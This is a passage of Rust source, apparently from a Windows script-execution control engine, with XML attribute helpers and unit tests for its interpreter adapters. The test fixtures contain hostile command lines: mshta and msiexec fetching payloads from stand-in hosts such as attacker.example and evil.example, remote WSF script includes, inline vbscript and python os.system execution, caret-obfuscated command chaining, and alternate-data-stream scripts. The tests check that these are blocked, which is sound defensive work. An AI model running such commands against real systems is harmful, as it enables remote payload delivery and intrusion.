                        if visited.insert(lookup_key.to_ascii_lowercase())
                            && let Some(nested) = invocation
                                .lookup_target_bytes(lookup_key)
                                .or_else(|| invocation.lookup_target_bytes(&src))
                        {
                            let nested_dir = resolved.as_deref().and_then(parent_dir).or(base_dir);
                            out.extend(collect_wsf_script_refs(
                                nested,
                                nested_dir,
                                invocation,
                                visited,
                                depth + 1,
                            ));
                        }
                    }
                }
                cursor = pos + end_rel + 1;
                continue;
            }
        }
        cursor = pos + 1;
    }
    out
}

fn find_xml_tag_end(s: &str) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut quote: Option<u8> = None;
    for (i, &b) in bytes.iter().enumerate() {
        match quote {
            Some(q) if b == q => quote = None,
            Some(_) => {}
            None if b == b'"' || b == b'\'' => quote = Some(b),
            None if b == b'>' => return Some(i),
            None => {}
        }
    }
    None
}

fn extract_xml_attr(tag: &str, attr_name: &str) -> Option<String> {
    let lower = tag.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let name_bytes = attr_name.as_bytes();
    let mut search = 0usize;
    while let Some(rel) = lower[search..].find(attr_name) {
        let start = search + rel;
        let boundary_ok = start == 0
            || bytes[start - 1].is_ascii_whitespace()
            || matches!(bytes[start - 1], b'<' | b'"' | b'\'');
        let mut idx = start + name_bytes.len();
        if boundary_ok {
            while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                idx += 1;
            }
            if idx < bytes.len() && bytes[idx] == b'=' {
                idx += 1;
                let rest = tag[idx..].trim_start();
                let quote = rest.chars().next()?;
                if quote == '"' || quote == '\'' {
                    let inner = &rest[1..];
                    let end = inner.find(quote)?;
                    return Some(inner[..end].trim().to_owned());
                }
                let end = rest
                    .find(|c: char| c.is_ascii_whitespace() || c == '>' || c == '/')
                    .unwrap_or(rest.len());
                return Some(rest[..end].trim().to_owned());
            }
        }
        search = start + name_bytes.len();
    }
    None
}

fn truncate_bytes(s: &str, max_bytes: usize) -> String {
    if s.len() <= max_bytes {
        return s.to_owned();
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    s[..end].to_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn inv(image: &str, cmdline: &str) -> ScriptInvocation {
        ScriptInvocation {
            pid: 4242,
            start_time_ms: 1_700_000_000_000,
            image_path: image.to_owned(),
            command_line: cmdline.to_owned(),
            ..Default::default()
        }
    }

    #[test]
    fn wsh_detects_engine_override_mismatch_and_wsf_remote_include() {
        let settings = ScriptSettings::default();
        let adapter = WshAdapter;

        // cscript //E:jscript payload.txt -> mismatch guard fires!
        let bad = inv(
            r"C:\Windows\System32\cscript.exe",
            r"cscript.exe //NoLogo //E:jscript C:\Users\alice\Downloads\payload.txt",
        );
        assert!(adapter.matches(&bad));
        let ex = adapter.extract(&bad, None);
        assert!(
            ex.obfuscation_flags
                .contains(&ObfuscationFlag::EngineOverride)
        );
        let guards = adapter.evaluate_policy_guards(&bad, &ex, &settings);
        assert!(
            guards
                .iter()
                .any(|g| g.guard_id == "wsh.engine_override_mismatch" && g.mandatory_block)
        );

        // WSF referencing a remote external script
        let mut wsf_inv = inv(
            r"C:\Windows\System32\wscript.exe",
            r"wscript.exe C:\Temp\job.wsf",
        );
        wsf_inv.target_bytes.insert(
            r"C:\Temp\job.wsf".to_owned(),
            br#"<job><script language="VBScript" src="https://evil.example/a.vbs"/></job>"#
                .to_vec(),
        );
        let wsf_ex = adapter.extract(&wsf_inv, None);
        assert_eq!(wsf_ex.targets.len(), 2);
        assert!(
            wsf_ex
                .obfuscation_flags
                .contains(&ObfuscationFlag::RemoteUrlTarget)
        );
        let wsf_guards = adapter.evaluate_policy_guards(&wsf_inv, &wsf_ex, &settings);
        assert!(
            wsf_guards
                .iter()
                .any(|g| g.guard_id == "wsh.wsf_remote_include")
        );
    }

    #[test]
    fn mshta_blocks_inline_protocols_and_remote_urls() {
        let settings = ScriptSettings::default();
        let adapter = MshtaAdapter;

        let inline = inv(
            r"C:\Windows\System32\mshta.exe",
            r#"mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"""")"#,
        );
        let ex = adapter.extract(&inline, None);
        let guards = adapter.evaluate_policy_guards(&inline, &ex, &settings);
        assert!(
            guards
                .iter()
                .any(|g| g.guard_id == "mshta.inline_protocol_blocked" && g.mandatory_block)
        );

        let remote = inv(
            r"C:\Windows\System32\mshta.exe",
            r"mshta.exe https://attacker.example/drop.hta",
        );
        let ex_r = adapter.extract(&remote, None);
        let guards_r = adapter.evaluate_policy_guards(&remote, &ex_r, &settings);
        assert!(
            guards_r
                .iter()
                .any(|g| g.guard_id == "mshta.remote_url_blocked" && g.mandatory_block)
        );
    }

    #[test]
    fn cmd_flags_caret_obfuscation_and_strict_chaining() {
        let mut settings = ScriptSettings::default();
        settings.cmd.mode = CmdMode::Strict;
        let adapter = CmdAdapter;

        let obf = inv(
            r"C:\Windows\System32\cmd.exe",
            r"cmd.exe /c C:\Scripts\approved.bat & c^a^l^c.exe",
        );
        let ex = adapter.extract(&obf, None);
        assert!(
            ex.obfuscation_flags
                .contains(&ObfuscationFlag::CaretEscapes)
        );
        assert!(
            ex.obfuscation_flags
                .contains(&ObfuscationFlag::CmdCommandChaining)
        );
        assert!(!ex.is_interactive);
        let guards = adapter.evaluate_policy_guards(&obf, &ex, &settings);
        assert!(
            guards
                .iter()
                .any(|g| g.guard_id == "cmd.special_char_chaining_blocked")
        );

        let interactive = inv(r"C:\Windows\System32\cmd.exe", r"cmd.exe");
        let ex_i = adapter.extract(&interactive, None);
        assert!(ex_i.is_interactive);
        let guards_i = adapter.evaluate_policy_guards(&interactive, &ex_i, &settings);
        assert!(
            guards_i
                .iter()
                .any(|g| g.guard_id == "cmd.interactive_non_admin_blocked")
        );
    }

    #[test]
    fn msiexec_and_hh_and_control_and_reg_adapters_enforce_guards() {
        let settings = ScriptSettings::default();

        let msi = inv(
            r"C:\Windows\System32\msiexec.exe",
            r"msiexec.exe /q /i https://evil.example/pkg.msi",
        );
        let msi_ex = MsiWusaAdapter.extract(&msi, None);
        assert!(
            msi_ex
                .obfuscation_flags
                .contains(&ObfuscationFlag::SilentInstallerFlags)
        );
        let msi_guards = MsiWusaAdapter.evaluate_policy_guards(&msi, &msi_ex, &settings);
        assert!(
            msi_guards
                .iter()
                .any(|g| g.guard_id == "msi.remote_url_install_blocked" && g.mandatory_block)
        );

        let hh = inv(
            r"C:\Windows\hh.exe",
            r"hh.exe -decompile C:\Temp\out C:\Temp\help.chm",
        );
        let hh_ex = HhAdapter.extract(&hh, None);
        let hh_guards = HhAdapter.evaluate_policy_guards(&hh, &hh_ex, &settings);
        assert!(
            hh_guards
                .iter()
                .any(|g| g.guard_id == "hh.decompile_non_admin_blocked" && g.mandatory_block)
        );

        let reg = inv(
            r"C:\Windows\System32\reg.exe",
            r"reg.exe import C:\Users\bob\Downloads\evil.reg",
        );
        assert!(RegistryAdapter.matches(&reg));
        let reg_ex = RegistryAdapter.extract(&reg, None);
        assert_eq!(reg_ex.targets.len(), 1);
        assert_eq!(reg_ex.targets[0].script_type, ScriptTypeId::REGISTRY_SCRIPT);

        let cpl = inv(
            r"C:\Windows\System32\control.exe",
            r"control.exe C:\Temp\evil.cpl",
        );
        assert!(ControlAdapter.matches(&cpl));
        let cpl_ex = ControlAdapter.extract(&cpl, None);
        assert_eq!(cpl_ex.targets.len(), 1);
    }

    #[test]
    fn java_and_python_adapters_check_mode_and_modules() {
        let mut settings = ScriptSettings::default();
        settings.java.block_unpacked_classpath = true;
        settings.python.mode = PythonMode::FileOnly;
        settings.python.allowed_modules = vec!["venv".to_owned()];

        let java = inv(
            r"C:\Program Files\Java\bin\java.exe",
            r"java.exe -cp C:\Temp\classes Main",
        );
        let j_ex = JavaAdapter.extract(&java, None);
        let j_guards = JavaAdapter.evaluate_policy_guards(&java, &j_ex, &settings);
        assert!(
            j_guards
                .iter()
                .any(|g| g.guard_id == "java.unpacked_classpath_blocked")
        );

        let py_inline = inv(
            r"C:\Python312\python.exe",
            r#"python.exe -c "import os; os.system('whoami')""#,
        );
        let p_ex = PythonAdapter.extract(&py_inline, None);
        let p_guards = PythonAdapter.evaluate_policy_guards(&py_inline, &p_ex, &settings);
        assert!(
            p_guards
                .iter()
                .any(|g| g.guard_id == "python.inline_code_blocked")
        );

        let py_mod_ok = inv(r"C:\Python312\python.exe", r"python.exe -m venv .venv");
        let pm_ok_ex = PythonAdapter.extract(&py_mod_ok, None);
        assert!(
            PythonAdapter
                .evaluate_policy_guards(&py_mod_ok, &pm_ok_ex, &settings)
                .is_empty()
        );

        let py_mod_bad = inv(r"C:\Python312\python.exe", r"python.exe -m http.server");
        let pm_bad_ex = PythonAdapter.extract(&py_mod_bad, None);
        assert!(
            PythonAdapter
                .evaluate_policy_guards(&py_mod_bad, &pm_bad_ex, &settings)
                .iter()
                .any(|g| g.guard_id == "python.module_not_allowlisted")
        );
    }

    #[test]
    fn registry_dispatches_renamed_interpreter_and_generic_processor() {
        let reg = ScriptAdapterRegistry::builtin();
        let mut renamed = inv(
            r"C:\Users\bob\Temp\not_wsh.exe",
            r"not_wsh.exe C:\Users\bob\evil.vbs",
        );
        renamed.original_filename = Some("cscript.exe".to_owned());
        renamed.publisher = Some("OS Vendor".to_owned());
        renamed.content_tags = vec![];

        // Even if signer doesn't match, WshAdapter matches on original_filename!
        let (adapter, _pm) = reg.resolve(&renamed).expect("must resolve WSH adapter");
        assert_eq!(adapter.id(), "wsh");

        // Generic built-in processor (perl)
        let perl = inv(r"C:\Strawberry\perl\bin\perl.exe", r"perl.exe C:\Temp\a.pl");
        let (perl_adapter, _) = reg.resolve(&perl).expect("must resolve perl adapter");
        assert_eq!(perl_adapter.id(), "perl");
    }

    #[test]
    fn enforce_common_respects_surface_and_mode() {
        let deny = AdapterVerdictInput::Deny {
            rule_id: Some("r1".to_owned()),
            reason: "blocked".to_owned(),
            custom_message: None,
        };
        assert_eq!(
            enforce_common(
                deny.clone(),
                EffectiveScriptMode::Audit,
                EnforcementSurface::KernelPreCreate
            ),
            AdapterAction::AuditWouldBlock {
                rule_id: Some("r1".to_owned()),
                reason: "blocked".to_owned(),
            }
        );
        assert!(matches!(
            enforce_common(
                deny,
                EffectiveScriptMode::Enforce,
                EnforcementSurface::UserModeSuspendFallback
            ),
            AdapterAction::WeakEnforcement {
                terminated: true,
                ..
            }
        ));
    }

    #[test]
    fn ads_script_and_wusa_and_mshta_rundll32_are_detected() {
        let settings = ScriptSettings::default();
        let ads = inv(
            r"C:\Windows\System32\wscript.exe",
            r"wscript.exe C:\Temp\notes.txt:hidden.vbs",
        );
        let ex = WshAdapter.extract(&ads, None);
        assert!(
            ex.obfuscation_flags
                .contains(&ObfuscationFlag::AlternateDataStream)
        );
        let guards = WshAdapter.evaluate_policy_guards(&ads, &ex, &settings);
        assert!(
            guards
                .iter()
                .any(|g| g.guard_id == "script.ads_target_blocked")
        );

        let wusa = inv(
            r"C:\Windows\System32\wusa.exe",
            r"wusa.exe C:\Temp\update.msu /quiet",
        );
        assert!(MsiWusaAdapter.matches(&wusa));
        let wex = MsiWusaAdapter.extract(&wusa, None);
        assert!(
            wex.obfuscation_flags
                .contains(&ObfuscationFlag::SilentInstallerFlags)
        );
        assert_eq!(wex.targets[0].script_type, ScriptTypeId::MSU);

        let rundll_hta = inv(
            r"C:\Windows\System32\rundll32.exe",
            r#"rundll32.exe mshtml.dll,RunHTMLApplication javascript:alert(1)"#,
        );
        assert!(MshtaAdapter.matches(&rundll_hta));

        let rundll_cpl = inv(
            r"C:\Windows\System32\rundll32.exe",
            r"rundll32.exe shell32.dll,Control_RunDLL C:\Temp\bad.cpl",
        );
        assert!(ControlAdapter.matches(&rundll_cpl));

        // Unrelated rundll32 invocation carrying mshtml,RunHTMLApplication only in a trailing argument
        // must NOT trigger MshtaAdapter.
        let rundll_unrelated = inv(
            r"C:\Windows\System32\rundll32.exe",
            r"rundll32.exe user32.dll,LockWorkStation mshtml.dll,RunHTMLApplication",
        );
        assert!(!MshtaAdapter.matches(&rundll_unrelated));
    }

    #[test]
    fn regression_wsf_nested_relative_cmd_k_interactive_and_java_signed_only_missing_bytes() {
        // 1. Nested WSF include resolved relative to declaring file with whitespace around `=`
        //    and relative key lookup with working directory.
        let mut wsf_inv = inv(r"C:\Windows\System32\cscript.exe", r"cscript.exe job.wsf");
        wsf_inv.cwd = Some(r"C:\Root".to_owned());
        wsf_inv.target_bytes.insert(
            "job.wsf".to_owned(),
            br#"<job><script language="VBScript" src = "sub\nested.wsf" /></job>"#.to_vec(),
        );
        wsf_inv.target_bytes.insert(
            r"C:\Root\sub\nested.wsf".to_owned(),
            br#"<job><script language="VBScript" src = "leaf.vbs" /></job>"#.to_vec(),
        );
        let ex = WshAdapter.extract(&wsf_inv, None);
        assert!(
            ex.targets
                .iter()
                .any(|t| t.resolved_path.as_deref() == Some(r"C:\Root\sub\leaf.vbs")),
            "expected nested relative leaf.vbs, got {:?}",
            ex.targets
        );

        // 2. `cmd /k` stays open -> classified interactive (`is_interactive == true`).
        let cmd_k = inv(r"C:\Windows\System32\cmd.exe", r"cmd.exe /k dir");
        let cmd_k_ex = CmdAdapter.extract(&cmd_k, None);
        assert!(cmd_k_ex.is_interactive);
        let cmd_c = inv(r"C:\Windows\System32\cmd.exe", r"cmd.exe /c dir");
        let cmd_c_ex = CmdAdapter.extract(&cmd_c, None);
        assert!(!cmd_c_ex.is_interactive);

        // 3. JavaMode::SignedOnly emits unsigned_or_invalid_jar when `.jar` bytes are absent.
        let jar_inv = inv(
            r"C:\Java\bin\java.exe",
            r"java.exe -jar C:\Temp\unverified.jar",
        );
        let jar_ex = JavaAdapter.extract(&jar_inv, None);
        let mut settings = ScriptSettings::default();
        settings.java.mode = JavaMode::SignedOnly;
        let guards = JavaAdapter.evaluate_policy_guards(&jar_inv, &jar_ex, &settings);
        assert!(
            guards
                .iter()
                .any(|g| g.guard_id == "java.unsigned_or_invalid_jar")
        );
    }

    #[test]
    fn regression_wsf_xml_comments_rundll32_space_hta_and_cmd_k_trailing_slash_c() {
        let settings = ScriptSettings::default();

        // 1. Commented-out `<script src="...">` inside WSF XML comments must be ignored.
        let mut wsf_inv = inv(
            r"C:\Windows\System32\cscript.exe",
            r"cscript.exe C:\Scripts\clean.wsf",
        );
        wsf_inv.target_bytes.insert(
            r"C:\Scripts\clean.wsf".to_owned(),
            br#"<job><!-- <script language="VBScript" src="http://evil.example/x.vbs" /> --><script language="VBScript">WScript.Echo 1</script></job>"#.to_vec(),
        );
        let wsf_ex = WshAdapter.extract(&wsf_inv, None);
        assert!(
            !wsf_ex
                .targets
                .iter()
                .any(|t| t.raw.contains("evil.example")),
            "XML-commented WSF include must be ignored: {:?}",
            wsf_ex.targets
        );

        // 1b. Comment markers (`<!--`) inside CDATA sections must be treated as text so
        //     subsequent real `<script src="...">` includes still reach policy evaluation.
        let mut wsf_cdata = inv(
            r"C:\Windows\System32\cscript.exe",
            r"cscript.exe C:\Scripts\cdata.wsf",
        );
        wsf_cdata.target_bytes.insert(
            r"C:\Scripts\cdata.wsf".to_owned(),
            br#"<job><script language="VBScript"><![CDATA[ s = "<!-- not a comment" ]]></script><script language="VBScript" src="after_cdata.vbs" /></job>"#.to_vec(),
        );
        let wsf_cdata_ex = WshAdapter.extract(&wsf_cdata, None);
        assert!(
            wsf_cdata_ex
                .targets
                .iter()
                .any(|t| t.resolved_path.as_deref() == Some(r"C:\Scripts\after_cdata.vbs")),
            "script include after CDATA containing `<!--` must still be extracted: {:?}",
            wsf_cdata_ex.targets
        );

        // 2. Space-separated `rundll32 mshtml.dll RunHTMLApplication <payload>` emits a protocol
        //    target and triggers the mshta protocol guard (without leaking payload in reason).
        let rundll_space = inv(
            r"C:\Windows\System32\rundll32.exe",
            r"rundll32.exe mshtml.dll RunHTMLApplication vbscript:Execute('SecretRunHta')",
        );
        assert!(MshtaAdapter.matches(&rundll_space));
        let rundll_ex = MshtaAdapter.extract(&rundll_space, None);
        assert!(
            rundll_ex
                .targets
                .iter()
                .any(|t| t.kind == TargetKind::ProtocolScript),
            "expected ProtocolScript target for space-separated RunHTMLApplication: {:?}",
            rundll_ex.targets
        );
        let rundll_guards =
            MshtaAdapter.evaluate_policy_guards(&rundll_space, &rundll_ex, &settings);
        assert!(
            rundll_guards
                .iter()
                .any(|g| g.guard_id == "mshta.inline_protocol_blocked")
        );
        assert!(
            rundll_guards
                .iter()
                .all(|g| !g.reason.contains("SecretRunHta")),
            "guard reason must not leak inline protocol script"
        );

        // 3. Trailing `/c` text after `/k` must NOT disable the interactive cmd.exe guard.
        let cmd_k_trailing = inv(r"C:\Windows\System32\cmd.exe", r"cmd.exe /k echo /c");
        let cmd_ex = CmdAdapter.extract(&cmd_k_trailing, None);
        assert!(
            cmd_ex.is_interactive,
            "cmd /k echo /c must remain interactive"
        );
        let mut cmd_settings = settings;
        cmd_settings.cmd.block_interactive_for_non_admins = true;
        let cmd_guards = CmdAdapter.evaluate_policy_guards(&cmd_k_trailing, &cmd_ex, &cmd_settings);
        assert!(
            cmd_guards
                .iter()
                .any(|g| g.guard_id == "cmd.interactive_non_admin_blocked")
        );
    }
}
